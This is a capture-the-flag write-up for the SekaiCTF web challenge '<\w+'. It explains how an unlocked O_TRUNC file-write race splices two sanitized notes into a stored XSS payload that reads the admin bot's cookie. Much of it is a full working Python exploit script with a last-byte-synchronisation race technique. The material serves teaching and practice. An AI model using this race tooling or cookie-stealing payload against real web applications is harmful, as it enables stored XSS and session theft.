# &lt;\w+ — Web (439 pts)

**Flag:** `SEKAI{l0g1c_l1v3s_1n_c0d3..._vuln_l1v3s_1n_t1m3!}`

## Challenge

**Remote:** `https://ltw.chals.sekai.team`

> HTML unescape + Regex to delete all = What can I do?
>
> This challenge does not have access to internet, use `console.log` to exfil :)

A Go note-taking app lets you create and edit short notes (≤128 bytes). Notes are served raw as `text/html`, making stored XSS the goal. An Admin bot (hCaptcha-gated submit form) visits a given note URL; the bot's `FLAG` cookie holds the flag. Because the bot has no outbound internet, exfiltration must go through `console.log` — the bot's console output is returned to the submitter.

Handout: `web_<_w+.tar.gz` — a single Go binary (`main.go`) plus an nginx reverse-proxy config and `compose.yml`.

## Recon

The `sanitizer` function in `main.go` applies three transformations in sequence:

```go
sanitized := bluemonday.StrictPolicy().Sanitize(msg)   // 1. strict HTML sanitizer
sanitized = strings.ReplaceAll(sanitized, "&lt;", "<") // 2. unescape &lt; → <
sanitized = strings.ReplaceAll(sanitized, "&gt;", ">") // 3. unescape &gt; → >
var reHTML = regexp.MustCompile(`<(/)?\w+`)
sanitized = reHTML.ReplaceAllString(sanitized, "")     // 4. strip <tag and </tag
```

`bluemonday.StrictPolicy()` escapes all HTML, turning `<` into `&lt;`. Step 2/3 then re-introduce the literal angle brackets — but step 4 deletes every pattern matching `<(/)?\w+`, i.e. every opening or closing tag name. The challenge title `<\w+` is literally the regex the sanitizer applies.

**Single-request analysis:** after these four steps, no single write can produce a fresh `<tagname` prefix in the stored output. Dead ends confirmed: escaped XSS payloads (`&lt;script&gt;…`), `<img onerror=…>`, `<svg/onload=…>`, and various malformed forms all reduce to inert text. The sanitizer is sound against any one write.

**The file-write path (the race surface):** both `POST /create` and `PUT /notes/{id}` open the note file with `os.O_WRONLY|os.O_TRUNC` and then call `f.Write` without any file lock:

```go
f, err := os.OpenFile(filePath, os.O_WRONLY|os.O_TRUNC, 0644)
// … no flock, no mutex …
f.Write([]byte(sanitized))
```

`O_TRUNC` zeros the file at `open()` time (kernel call), but the write from handler A and the write from handler B are two separate system calls. If two `PUT` requests run concurrently, the sequence can be:

```
A: open+truncate   (file = "")
B: open+truncate   (file = "")
A: write("Xscript>JS</script>")  → file = "Xscript>JS</script>"
B: write("<")                    → file = "<"          (B is shorter, only overwrites first byte)
```

Wait — `O_TRUNC` truncates at open, so after both opens the file is empty. Then A writes the long string, then B writes `<` (1 byte). The write of `<` only writes the first byte, leaving the rest of A's data in place because there is no second truncation — the file position after `O_TRUNC` is zero for both, but the shorter write leaves the tail of the longer write untouched.

Result: the file on disk becomes `<script>JS</script>` — a valid, executable script tag.

## Vulnerability / key insight

**Class: O_TRUNC file-splice race (TOCTOU on a write path without a file lock).**

The vulnerability is not in the sanitizer logic itself but in the *temporal gap* between the `O_TRUNC` open and the `Write` call. Two concurrent requests both open (and thereby truncate) the same file to zero length, then write independently. The kernel does not serialize these writes. If the short write (`<`, 1 byte) completes *after* the long write (`script>JS</script>`, N bytes), only the first byte is overwritten, splicing the two outputs together into content that neither write could have produced alone.

**General lesson:** any file path that uses `O_TRUNC` without a lock (flock, mutex, rename-into-place) is vulnerable to this splice when concurrent writers can be induced. The exploit does not need the race to be deterministic — it only needs to win once, and the note persists until a fresh write overwrites it.

**Why two safe outputs combine into an unsafe one:**

- Long output (sanitizer rejects `<script>…` but accepts): `Xscript>JS</script>`
  - `<` at position 0 is absent; the word `script` starts at position 0 — no tag pattern.
- Short output: `<` (a lone angle bracket — the regex `<(/)?\w+` matches nothing here because there is no word character following `<`).
- Spliced file (short-write byte 0 over long-write byte 0): `<script>JS</script>` — valid HTML, executes as JavaScript.

The key structural requirement is that the long payload satisfies `sanitized[1:] == "script>JS</script>"` so that prepending `<` (the short output's entire content) reconstructs the tag. The payload encoding achieves this by writing `Xscript&gt;{js}&lt;&lt;x/script&gt;` into the form field, which sanitizer-transforms to `Xscript>JS</script>` (the `X` is the sacrificial first byte).

## Exploitation

### Step 1 — build the payloads

The `make_payloads` function constructs and verifies the pair:

```python
def make_payloads(js: str) -> tuple[str, str, str]:
    long_msg = f"Xscript&gt;{js}&lt;&lt;x/script&gt;"
    short_msg = "&lt;"
    long_out = post_filter(long_msg)   # → "Xscript>JS</script>"
    final = post_filter(short_msg) + long_out[1:]  # → "<script>JS</script>"
    want = f"<script>{js}</script>"
    assert final == want
    return long_msg, short_msg, want
```

The function asserts the splice model matches expectations before touching the network. The long message must also stay within the 128-byte limit.

### Step 2 — create (or reuse) a note

```python
note_id = create(base_url)   # POST /create with a dummy body → redirect → UUID
```

### Step 3 — race the two PUT requests

The naive `--strategy threaded` mode fires both payloads in a thread pool. For a low-latency shared service this is often sufficient. For higher reliability the `--strategy prepared` mode pre-sends all HTTP headers + body-minus-last-byte over pre-opened TLS connections (the "last-byte synchronization" technique), then triggers all writes nearly simultaneously with a final single-byte `sendall`:

```python
# pre-stage: send headers + body[:-1] over open TLS socket
sock.sendall(head + body[:-1])
# trigger: send the final byte to all sockets nearly simultaneously
for kind, sock, last in items:
    sock.sendall(last)
```

This minimises the inter-arrival jitter between the two concurrent `f.Write` calls inside the Go process, maximising the probability of the interleaving described above.

The check after each round is a simple string match:

```python
html = get(base, note_id)
if want in html:
    print(f"hit_round={i} final_url=…/notes/{note_id}")
    return html
```

### Step 4 — submit the note URL to the Admin bot

Once a note contains `<script>console.log(document.cookie)</script>`, submit its URL to the hCaptcha-gated Admin bot form (operator action — never bypass a CAPTCHA). The bot visits the URL, the script runs in its context, and `document.cookie` (which includes `FLAG=SEKAI{…}`) is written to the bot's console log. The console output is returned to the submitter.

Winning note: `https://ltw.chals.sekai.team/notes/87949206-834f-4ee5-9b09-9d0fddc5d8dd`

### Full solve script

```python
#!/usr/bin/env python3
from __future__ import annotations

import argparse
import concurrent.futures
import http.client
import random
import re
import socket
import ssl
import sys
import time
import uuid
from dataclasses import dataclass
from urllib.parse import urlencode, urlsplit

TAG_RE = re.compile(r"<(/)?\w+", re.ASCII)


def post_filter(s: str) -> str:
    return TAG_RE.sub("", s.replace("&lt;", "<").replace("&gt;", ">"))


def make_payloads(js: str) -> tuple[str, str, str]:
    long_msg = f"Xscript&gt;{js}&lt;&lt;x/script&gt;"
    short_msg = "&lt;"
    long_out = post_filter(long_msg)
    final = post_filter(short_msg) + long_out[1:]
    want = f"<script>{js}</script>"
    if final != want:
        raise SystemExit(f"payload model failed: {final!r} != {want!r}")
    if len(long_msg.encode()) > 128:
        raise SystemExit(f"long payload is {len(long_msg.encode())} bytes, max is 128")
    return long_msg, short_msg, want


@dataclass
class Resp:
    status: int
    headers: dict[str, str]
    body: bytes


def req(method: str, url: str, body: bytes | None = None, timeout: float = 8.0) -> Resp:
    u = urlsplit(url)
    conn_cls = http.client.HTTPSConnection if u.scheme == "https" else http.client.HTTPConnection
    conn = conn_cls(u.hostname, u.port, timeout=timeout)
    path = u.path or "/"
    if u.query:
        path += "?" + u.query
    headers = {"Connection": "close", "User-Agent": "codex-ltw-solve/1.0"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        conn.request(method, path, body=body, headers=headers)
        r = conn.getresponse()
        return Resp(r.status, {k.lower(): v for k, v in r.getheaders()}, r.read())
    finally:
        conn.close()


def form(message: str) -> bytes:
    return urlencode({"message": message}).encode()


def create(base: str) -> str:
    r = req("POST", base.rstrip("/") + "/create", form("init"))
    if r.status not in (302, 303, 307, 308):
        raise RuntimeError(f"create failed: HTTP {r.status}: {r.body[:120]!r}")
    note_id = r.headers.get("location", "").rstrip("/").split("/")[-1]
    uuid.UUID(note_id)
    return note_id


def put(base: str, note_id: str, msg: str) -> int:
    return req("PUT", f"{base.rstrip('/')}/notes/{note_id}", form(msg), timeout=8.0).status


def get(base: str, note_id: str) -> str:
    for _ in range(6):
        try:
            r = req("GET", f"{base.rstrip('/')}/notes/{note_id}")
            if r.status == 200:
                return r.body.decode("utf-8", "replace")
        except Exception:
            pass
        time.sleep(0.5)
    return ""


def race(base: str, note_id: str, js: str, rounds: int, workers: int, pairs: int) -> str | None:
    long_msg, short_msg, want = make_payloads(js)
    print(f"note={base.rstrip('/')}/notes/{note_id}", flush=True)
    print(f"long={long_msg}", flush=True)
    print(f"short={short_msg}", flush=True)
    print(f"want={want}", flush=True)
    for i in range(1, rounds + 1):
        jobs = [long_msg, short_msg] * pairs
        random.shuffle(jobs)
        bad = 0
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
            futs = [ex.submit(put, base, note_id, msg) for msg in jobs]
            for fut in concurrent.futures.as_completed(futs):
                try:
                    if fut.result() not in (302, 303, 307, 308):
                        bad += 1
                except Exception:
                    bad += 1
        html = get(base, note_id)
        if html == want or want in html:
            print(f"hit_round={i}", flush=True)
            print(f"final_url={base.rstrip('/')}/notes/{note_id}", flush=True)
            print(f"final_body={html}", flush=True)
            return html
        if i == 1 or i % 10 == 0:
            print(f"round={i} bad={bad} body={html[:90]!r}", flush=True)
    return None


def prepare_put(base: str, note_id: str, msg: str) -> tuple[socket.socket, bytes]:
    u = urlsplit(base)
    port = u.port or (443 if u.scheme == "https" else 80)
    raw = socket.create_connection((u.hostname, port), timeout=8.0)
    raw.settimeout(8.0)
    if u.scheme == "https":
        ctx = ssl.create_default_context()
        s = ctx.wrap_socket(raw, server_hostname=u.hostname)
    else:
        s = raw
    body = form(msg)
    path = f"/notes/{note_id}"
    head = (
        f"PUT {path} HTTP/1.1\r\n"
        f"Host: {u.hostname}\r\n"
        "User-Agent: codex-ltw-prepared/1.0\r\n"
        "Connection: close\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        "\r\n"
    ).encode()
    s.sendall(head + body[:-1])
    return s, body[-1:]


def drain(sock: socket.socket) -> bool:
    try:
        while sock.recv(4096):
            pass
        return True
    except Exception:
        return False
    finally:
        try:
            sock.close()
        except Exception:
            pass


def prepared_round(base: str, note_id: str, long_msg: str, short_msg: str, pairs: int, phase: str, delay_us: int) -> int:
    items: list[tuple[str, socket.socket, bytes]] = []
    bad = 0
    jobs = [("long", long_msg), ("short", short_msg)] * pairs
    random.shuffle(jobs)
    for kind, msg in jobs:
        try:
            sock, last = prepare_put(base, note_id, msg)
            items.append((kind, sock, last))
        except Exception:
            bad += 1
    if phase in ("short-long", "long-short"):
        shorts = [x for x in items if x[0] == "short"]
        longs = [x for x in items if x[0] == "long"]
        random.shuffle(shorts)
        random.shuffle(longs)
        paired: list[tuple[str, socket.socket, bytes]] = []
        for a, b in zip(shorts, longs):
            paired.extend([a, b] if phase == "short-long" else [b, a])
        paired.extend(shorts[len(longs):])
        paired.extend(longs[len(shorts):])
        items = paired
    elif phase == "short-first":
        items.sort(key=lambda x: 0 if x[0] == "short" else 1)
    elif phase == "long-first":
        items.sort(key=lambda x: 0 if x[0] == "long" else 1)
    else:
        random.shuffle(items)

    last_kind = None
    for kind, sock, last in items:
        if last_kind is not None and kind != last_kind and delay_us > 0:
            time.sleep(delay_us / 1_000_000)
        try:
            sock.sendall(last)
        except Exception:
            bad += 1
        last_kind = kind

    with concurrent.futures.ThreadPoolExecutor(max_workers=min(128, max(1, len(items)))) as ex:
        for ok in ex.map(lambda x: drain(x[1]), items):
            if not ok:
                bad += 1
    return bad


def race_prepared(
    base: str,
    note_id: str,
    js: str,
    rounds: int,
    pairs: int,
    phase: str,
    delay_us: int,
) -> str | None:
    long_msg, short_msg, want = make_payloads(js)
    print(f"note={base.rstrip('/')}/notes/{note_id}", flush=True)
    print(f"long={long_msg}", flush=True)
    print(f"short={short_msg}", flush=True)
    print(f"want={want}", flush=True)
    print(f"strategy=prepared phase={phase} delay_us={delay_us}", flush=True)
    for i in range(1, rounds + 1):
        bad = prepared_round(base, note_id, long_msg, short_msg, pairs, phase, delay_us)
        html = get(base, note_id)
        if html == want or want in html:
            print(f"hit_round={i}", flush=True)
            print(f"final_url={base.rstrip('/')}/notes/{note_id}", flush=True)
            print(f"final_body={html}", flush=True)
            return html
        if i == 1 or i % 5 == 0:
            print(f"round={i} bad={bad} body={html[:90]!r}", flush=True)
    return None


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="https://ltw.chals.sekai.team")
    ap.add_argument("--note-id")
    ap.add_argument("--js", default="console.log(document.cookie)")
    ap.add_argument("--rounds", type=int, default=120)
    ap.add_argument("--workers", type=int, default=48)
    ap.add_argument("--pairs", type=int, default=48)
    ap.add_argument("--strategy", choices=("threaded", "prepared"), default="threaded")
    ap.add_argument("--phase", choices=("random", "short-first", "long-first", "short-long", "long-short"), default="random")
    ap.add_argument("--delay-us", type=int, default=0)
    args = ap.parse_args()

    make_payloads(args.js)
    note_id = args.note_id or create(args.base_url)
    if args.strategy == "prepared":
        html = race_prepared(args.base_url, note_id, args.js, args.rounds, args.pairs, args.phase, args.delay_us)
    else:
        html = race(args.base_url, args.note_id or note_id, args.js, args.rounds, args.workers, args.pairs)
    return 0 if html is not None else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Usage (live):**

```bash
# Step 1 — win the race (prepared mode for tighter timing)
python3 solve_live.py --strategy prepared --phase short-long --pairs 48 --rounds 120

# Output includes: note=https://ltw.chals.sekai.team/notes/<UUID>
# When "hit_round=N" appears, note the UUID.

# Step 2 — operator submits the note URL to the Admin bot hCaptcha form manually.
# Admin bot console output returns FLAG=SEKAI{…}
```

## Flag + lesson

`SEKAI{l0g1c_l1v3s_1n_c0d3..._vuln_l1v3s_1n_t1m3!}`

The sanitizer correctly prevents any *single* write from storing a valid HTML tag — but the vulnerability lives in *time*, not in the logic. Using `O_TRUNC` without a file lock creates a window where two concurrent writes can be interleaved at the kernel level, splicing two individually safe outputs into one unsafe stored value. The prepared-connection last-byte-sync technique tightens the race window across a TLS connection by pre-sending all but the final byte of each request, then releasing all final bytes nearly simultaneously. The flag text encodes the lesson directly: `l0g1c_l1v3s_1n_c0d3..._vuln_l1v3s_1n_t1m3` — logic lives in code, vulnerability lives in time.
